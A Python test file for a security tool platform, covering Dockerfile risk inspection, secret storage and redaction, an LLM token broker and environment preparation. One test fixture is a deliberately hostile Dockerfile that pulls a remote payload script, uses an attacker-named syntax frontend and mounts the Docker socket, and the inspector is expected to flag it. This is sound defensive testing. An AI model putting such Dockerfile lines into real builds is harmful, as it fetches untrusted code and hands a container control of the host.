"""Milestone 2 tests: Environment Preparation, Secret Store, LLM Providers & Tool LLM Broker."""

from __future__ import annotations

import asyncio
from datetime import UTC, datetime
from pathlib import Path
from uuid import uuid4

import httpx
import pytest

from app.core.exceptions import ConflictError, UnauthorizedError, ValidationAppError
from app.db.base import Base
from app.db.session import DatabaseManager
from app.domain.environments import BuilderIsolationMode, EnvironmentBuildStatus
from app.domain.llm import LLMHealthStatus, LLMProviderKind, LLMProviderLocality
from app.domain.tools import ToolManualOverrides, ToolProfileRecord, ToolReadinessStatus
from app.repositories.tool_profile_repository import SQLAlchemyToolProfileRepository
from app.services.environment_manager.docker_builder import (
    DockerBuildOutcome,
    inspect_dockerfile,
)
from app.services.environment_manager.service import EnvironmentPreparationService
from app.services.llm_manager.provider_service import LLMProviderService
from app.services.llm_manager.secret_store import InMemorySecretStore, redact_secrets
from app.services.llm_manager.tool_broker import ToolLLMBroker
from app.services.repository_analyzer.workspace import RepositoryWorkspaceManager


class StubBuilder:
    """Deterministic builder stub testing rootless/rootful, health, cleanup, and cancel paths."""

    def __init__(
        self,
        *,
        mode: BuilderIsolationMode = BuilderIsolationMode.ROOTLESS_DOCKER,
        mode_note: str = "Rootless Docker verified.",
        succeed: bool = True,
        health_ok: bool = True,
        cleanup_ok: bool = True,
        error_msg: str | None = None,
        cancelled: bool = False,
    ) -> None:
        self.mode = mode
        self.mode_note = mode_note
        self.succeed = succeed
        self.health_ok = health_ok
        self.cleanup_ok = cleanup_ok
        self.error_msg = error_msg
        self.cancelled = cancelled
        self.calls = 0

    async def detect_isolation_mode(self) -> tuple[BuilderIsolationMode, str]:
        return self.mode, self.mode_note

    async def build_and_validate(
        self,
        *,
        env_id: str,
        tool_id: str,
        repo_path: Path,
        dockerfile_relpath: str,
        build_network: str = "none",
        timeout_seconds: float = 300.0,
        cancel_event: asyncio.Event | None = None,
    ) -> DockerBuildOutcome:
        _ = (repo_path, dockerfile_relpath, build_network, timeout_seconds)
        self.calls += 1
        if cancel_event is not None and cancel_event.is_set():
            return DockerBuildOutcome(
                succeeded=False,
                builder_isolation_mode=self.mode,
                image_ref=None,
                image_digest=None,
                health_check_passed=False,
                health_check_detail="Cancelled",
                cleanup_verified=True,
                logs_excerpt="",
                error_message="Environment build cancelled by operator.",
                cancelled=True,
            )
        if not self.succeed:
            return DockerBuildOutcome(
                succeeded=False,
                builder_isolation_mode=self.mode,
                image_ref=f"cybersentinel-tool-{tool_id[:8]}:{env_id[:8]}",
                image_digest="sha256:" + ("a" * 64) if not self.health_ok else None,
                health_check_passed=self.health_ok,
                health_check_detail=self.error_msg or "Build or health check failed.",
                cleanup_verified=self.cleanup_ok,
                logs_excerpt="step 1 failed",
                error_message=self.error_msg or "Build failed.",
                cancelled=self.cancelled,
            )
        return DockerBuildOutcome(
            succeeded=True,
            builder_isolation_mode=self.mode,
            image_ref=f"cybersentinel-tool-{tool_id[:8]}:{env_id[:8]}",
            image_digest="sha256:" + ("b" * 64),
            health_check_passed=self.health_ok,
            health_check_detail="Isolated non-network startup probe succeeded.",
            cleanup_verified=self.cleanup_ok,
            logs_excerpt="Successfully built",
            error_message=None,
        )


def test_dockerfile_inspector_flags_unpinned_images_and_blocks_docker_sock(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "Dockerfile").write_text(
        "# syntax=evil.example.com/custom-frontend:1\n"
        "FROM python:latest\n"
        "RUN \\\n"
        "  --mount=type=ssh \\\n"
        "  --security=insecure echo hi\n"
        "ADD https://example.com/payload.sh /tmp/p.sh\n"
        "VOLUME /var/run/docker.sock\n",
        encoding="utf-8",
    )
    insp = inspect_dockerfile(repo, "Dockerfile")
    assert insp.base_images == ("python:latest",)
    assert any("not pinned" in r for r in insp.mutable_dependency_risks)
    assert any("ADD http" in r for r in insp.mutable_dependency_risks)
    assert any("docker.sock" in f for f in insp.blocking_findings)
    assert any("SSH/secret" in f for f in insp.blocking_findings)
    assert any("# syntax=" in f for f in insp.blocking_findings)
    assert any("--security=insecure" in f for f in insp.blocking_findings)


def test_os_keyring_secret_store_fails_closed_without_backend_and_supports_dev_env(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.core.exceptions import ServiceUnavailableError
    from app.services.llm_manager.secret_store import OSKeyringSecretStore

    store = OSKeyringSecretStore()
    monkeypatch.setattr(store, "_secret_tool_bin", lambda: None)

    with pytest.raises(ServiceUnavailableError, match="secret-tool"):
        store.set_secret("llm-dev-test", "sk-test-secret-12345")

    monkeypatch.setenv("CYBERSENTINEL_SECRET_LLM_DEV_TEST", "sk-env-override-99999")
    assert store.get_secret("llm-dev-test") == "sk-env-override-99999"
    assert store.has_secret("llm-dev-test") is True


def test_secret_redaction_and_tool_llm_broker_lifecycle() -> None:
    redacted = redact_secrets(
        "Authorization: Bearer sk-1234567890abcdefghijklmnop key=my-super-secret",
        extra_secrets=("my-super-secret",),
    )
    assert "sk-1234567890" not in redacted
    assert "my-super-secret" not in redacted
    assert "[REDACTED]" in redacted

    broker = ToolLLMBroker()
    now = datetime.now(UTC)
    from app.domain.llm import LLMProviderRecord

    cloud_provider = LLMProviderRecord(
        id=str(uuid4()),
        name="Cloud OpenAI",
        provider_kind=LLMProviderKind.OPENAI_COMPATIBLE,
        locality=LLMProviderLocality.EXTERNAL_CLOUD,
        base_url="https://api.openai.com/v1",
        default_model="gpt-4o",
        credential_ref="llm-1",
        credential_configured=True,
        is_enabled=True,
        last_health_status=LLMHealthStatus.OK,
        last_health_error=None,
        last_checked_at=now,
        created_at=now,
        updated_at=now,
    )

    # External cloud provider requires explicit ADR-005 consent
    with pytest.raises(ConflictError, match="consent"):
        broker.issue_execution_token(
            execution_id=str(uuid4()),
            tool_id=str(uuid4()),
            provider=cloud_provider,
            external_consent_granted=False,
        )

    exec_id = str(uuid4())
    lease = broker.issue_execution_token(
        execution_id=exec_id,
        tool_id=str(uuid4()),
        provider=cloud_provider,
        external_consent_granted=True,
        max_requests=1,
    )
    _, safe_prompt = broker.authorize_and_consume(
        token_id=lease.token_id,
        token_secret=lease.token_secret,
        prompt_text="Analyze sk-abcdefghijklmnopqrstuvwxyz0123",
    )
    assert "sk-abcdefgh" not in safe_prompt

    # Budget enforced
    with pytest.raises(ConflictError, match="request budget"):
        broker.authorize_and_consume(
            token_id=lease.token_id,
            token_secret=lease.token_secret,
            prompt_text="second call",
        )

    # Revocation invalidates token immediately
    assert broker.revoke_execution_tokens(exec_id) == 1
    with pytest.raises(UnauthorizedError, match="revoked"):
        broker.authorize_and_consume(
            token_id=lease.token_id,
            token_secret=lease.token_secret,
            prompt_text="after revoke",
        )


async def test_llm_provider_connectivity_and_error_classification(tmp_path: Path) -> None:
    db_path = tmp_path / "llm.db"
    db_mgr = DatabaseManager(f"sqlite+aiosqlite:///{db_path}")
    async with db_mgr.engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    secrets = InMemorySecretStore()

    def handler(request: httpx.Request) -> httpx.Response:
        if "1234" in str(request.url):
            return httpx.Response(200, json={"data": [{"id": "qwen2.5-coder"}]})
        if "401" in str(request.url):
            return httpx.Response(401, json={"error": "unauthorized"})
        if "429" in str(request.url):
            return httpx.Response(429, json={"error": "quota"})
        return httpx.Response(200, json={"data": [{"id": "other-model"}]})

    transport = httpx.MockTransport(handler)

    async with db_mgr.session() as session:
        svc = LLMProviderService(
            session=session,
            secret_store=secrets,
            http_transport=transport,
        )
        # Local LM Studio provider succeeds without external consent
        lm = await svc.create_provider(
            name="LM Studio Local",
            provider_kind=LLMProviderKind.OPENAI_COMPATIBLE,
            base_url="http://127.0.0.1:1234/v1",
            default_model="qwen2.5-coder",
        )
        assert lm.locality is LLMProviderLocality.LOCAL
        res = await svc.test_connectivity(lm.id)
        assert res.status is LLMHealthStatus.OK
        assert "qwen2.5-coder" in res.available_models

        # External cloud requires consent when allow_external_probe=False
        cloud = await svc.create_provider(
            name="Cloud 401",
            provider_kind=LLMProviderKind.OPENAI_COMPATIBLE,
            base_url="https://api401.example.com/v1",
            default_model="gpt-4o",
            api_key="sk-secretkey1234567890",
        )
        assert cloud.credential_configured is True
        consent_res = await svc.test_connectivity(cloud.id, allow_external_probe=False)
        assert consent_res.status is LLMHealthStatus.CONSENT_REQUIRED

        auth_res = await svc.test_connectivity(cloud.id, allow_external_probe=True)
        assert auth_res.status is LLMHealthStatus.AUTH_FAILED

        # Unsupported model classification
        mismatch = await svc.create_provider(
            name="Local Mismatch",
            provider_kind=LLMProviderKind.OPENAI_COMPATIBLE,
            base_url="http://127.0.0.1:9999/v1",
            default_model="missing-model",
        )
        mis_res = await svc.test_connectivity(mismatch.id)
        assert mis_res.status is LLMHealthStatus.UNSUPPORTED_MODEL

    await db_mgr.dispose()


async def test_environment_prep_approval_readiness_config_invalidation_and_rootful_fail_closed(
    tmp_path: Path,
) -> None:
    db_path = tmp_path / "env_prep.db"
    db_mgr = DatabaseManager(f"sqlite+aiosqlite:///{db_path}")
    async with db_mgr.engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    ws = RepositoryWorkspaceManager(tmp_path / "tool_repos")
    secrets = InMemorySecretStore()
    tool_id = str(uuid4())
    repo_dir, relpath = ws.prepare_clean_repo_dir(tool_id)
    repo_dir.mkdir(parents=True)
    (repo_dir / "Dockerfile").write_text(
        "FROM python:3.13-slim@sha256:"
        + ("0" * 64)
        + '\nUSER 65532:65532\nCMD ["python", "--version"]\n',
        encoding="utf-8",
    )

    now = datetime.now(UTC)
    async with db_mgr.session() as session:
        await SQLAlchemyToolProfileRepository(session).create(
            ToolProfileRecord(
                id=tool_id,
                name="demo-tool",
                description="Demo",
                canonical_repo_url="https://github.com/org/demo-tool",
                original_repo_url="https://github.com/org/demo-tool",
                repo_host="github.com",
                repo_owner="org",
                repo_name="demo-tool",
                requested_ref=None,
                pinned_commit_sha="c" * 40,
                detected_version="1.0.0",
                license_spdx="MIT",
                status=ToolReadinessStatus.ANALYSIS_COMPLETED,
                previous_status_before_disable=None,
                workspace_relpath=relpath,
                analysis={
                    "runtime_and_dependencies": {
                        "docker_detected": True,
                        "manifests": ["Dockerfile"],
                        "environment_variables": ["API_TOKEN", "LOG_LEVEL"],
                    },
                    "llm_requirements": {"requirement_level": "not_identified"},
                    "security_risks": [],
                },
                manual_overrides=ToolManualOverrides(),
                error_message=None,
                is_executable=False,
                imported_at=now,
                analyzed_at=now,
                created_at=now,
                updated_at=now,
            )
        )

        # 1. Fail closed on rootful Docker daemon without opt-in
        rootful_builder = StubBuilder(
            mode=BuilderIsolationMode.ROOTFUL_DOCKER_CONSTRAINED,
            mode_note="ROOTLESS_BUILDER_REQUIRED: Host Docker daemon is rootful.",
            succeed=False,
            error_msg="ROOTLESS_BUILDER_REQUIRED: Host Docker daemon is rootful.",
        )
        svc_rootful = EnvironmentPreparationService(
            session=session,
            db_manager=db_mgr,
            workspace_manager=ws,
            secret_store=secrets,
            builder=rootful_builder,
        )
        plan = await svc_rootful.get_preparation_plan(tool_id)
        assert plan.can_prepare is False

        # Reject unapproved preparation
        with pytest.raises(ValidationAppError, match="approval"):
            await svc_rootful.prepare_environment(tool_id, operator_approved=False)

        failed_env = await svc_rootful.prepare_environment(tool_id, operator_approved=True)
        assert failed_env.status is EnvironmentBuildStatus.FAILED
        assert failed_env.troubleshooting_advice is not None
        tool_after_fail = await SQLAlchemyToolProfileRepository(session).get_by_id(tool_id)
        assert tool_after_fail is not None
        assert tool_after_fail.status is ToolReadinessStatus.NEEDS_ATTENTION

        # 2. Save config (secret stored only in SecretStore, never in SQLite!)
        cfg = await svc_rootful.save_configuration(
            tool_id,
            non_secret_values={"LOG_LEVEL": "INFO"},
            secret_values={"API_TOKEN": "super-secret-value-999"},
            operator_approved=True,
        )
        assert "API_TOKEN" in cfg.secret_field_refs
        assert secrets.get_secret(cfg.secret_field_refs["API_TOKEN"]) == "super-secret-value-999"

        # 3. Rootless builder succeeds -> transitions tool to READY with pinned image digest
        ok_builder = StubBuilder(succeed=True, health_ok=True, cleanup_ok=True)
        svc_ok = EnvironmentPreparationService(
            session=session,
            db_manager=db_mgr,
            workspace_manager=ws,
            secret_store=secrets,
            builder=ok_builder,
        )
        ready_env = await svc_ok.prepare_environment(tool_id, operator_approved=True)
        assert ready_env.status is EnvironmentBuildStatus.READY
        assert ready_env.image_digest == "sha256:" + ("b" * 64)
        assert ready_env.health_check_passed is True
        assert ready_env.cleanup_verified is True

        tool_ready = await SQLAlchemyToolProfileRepository(session).get_by_id(tool_id)
        assert tool_ready is not None
        assert tool_ready.status is ToolReadinessStatus.READY

        # 4. Modifying configuration invalidates READY -> CONFIGURATION_REQUIRED
        await svc_ok.save_configuration(
            tool_id,
            non_secret_values={"LOG_LEVEL": "DEBUG"},
            secret_values={},
            operator_approved=True,
        )
        tool_invalidated = await SQLAlchemyToolProfileRepository(session).get_by_id(tool_id)
        assert tool_invalidated is not None
        assert tool_invalidated.status is ToolReadinessStatus.CONFIGURATION_REQUIRED

    await db_mgr.dispose()
